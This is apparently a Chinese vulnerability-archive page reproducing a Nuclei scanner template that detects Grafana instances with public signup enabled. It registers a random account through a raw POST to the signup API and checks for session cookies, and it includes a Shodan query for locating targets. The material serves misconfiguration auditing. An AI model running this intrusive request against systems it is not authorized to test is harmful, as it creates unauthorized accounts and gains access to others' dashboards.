---
title: 'grafana-public-signup: Grafana Public Signup'
cve: ''
severity: 中危
type: ''
vendor: grafana
product: Grafana
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/grafana-public-signup.yaml
biupoc_url: https://poc.biu.life/ti/91F9v8dsOguMi1rdkxG-4GJpuLdOtc8GzAI9FHXbgIcVnzMicsBvMgA6QWIMC1oiXTwcFoc_tJdk
references:
- https://www.scribd.com/document/750003702/nykaa
- https://grafana.com/auth/sign-up/create-user
- https://community.grafana.com/t/create-public-grafana-dashboards-without-login/34458
- https://oneuptime.com/blog/post/2025-12-17-grafana-public-dashboards-no-password/view
- https://grafana.com/docs/grafana-cloud/get-started/create-account/
- https://grafana.com/pricing/
- https://www.ddosi.org/one-fox-v5/
---

# grafana-public-signup: Grafana Public Signup

> 数据来源：[BiuPoC](https://poc.biu.life/ti/91F9v8dsOguMi1rdkxG-4GJpuLdOtc8GzAI9FHXbgIcVnzMicsBvMgA6QWIMC1oiXTwcFoc_tJdk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Grafana
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Public Signup is enabled on Grafana.

## PoC

```yaml
id: grafana-public-signup

info:
  name: Grafana Public Signup
  author: pdteam
  severity: medium
  description: Public Signup is enabled on Grafana.
  classification:
    cpe: cpe:2.3:a:grafana:grafana:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: grafana
    product: grafana
    shodan-query: title:"Grafana"
  tags: grafana,intrusive,misconfig,vuln

http:
  - raw:
      - |
        POST /api/user/signup/step2 HTTP/1.1
        Host: {{Hostname}}
        content-type: application/json
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}

        {"username":"{{randstr}}","password":"{{randstr_1}}"}

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "User sign up completed successfully"

      - type: word
        words:
          - "grafana_sess"
          - "grafana_user"
        condition: and
        part: header

      - type: status
        status:
          - 200
# digest: 490a0046304402207bdb050a0c68124bc27d87ff61e777eb137228c700cabddf7a572b7357b700480220756f3f49dfdb7472d59a2ab21b10530ad659a806b44dcfb913363e01a5a5cc86:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_grafana-public-signup-grafana-public-signup.yaml`](../../pocs/2025/2025_grafana-public-signup-grafana-public-signup.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/grafana-public-signup.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://grafana.com/auth/sign-up/create-user
- https://community.grafana.com/t/create-public-grafana-dashboards-without-login/34458
- https://oneuptime.com/blog/post/2025-12-17-grafana-public-dashboards-no-password/view
- https://grafana.com/docs/grafana-cloud/get-started/create-account/
- https://grafana.com/pricing/
- https://www.ddosi.org/one-fox-v5/
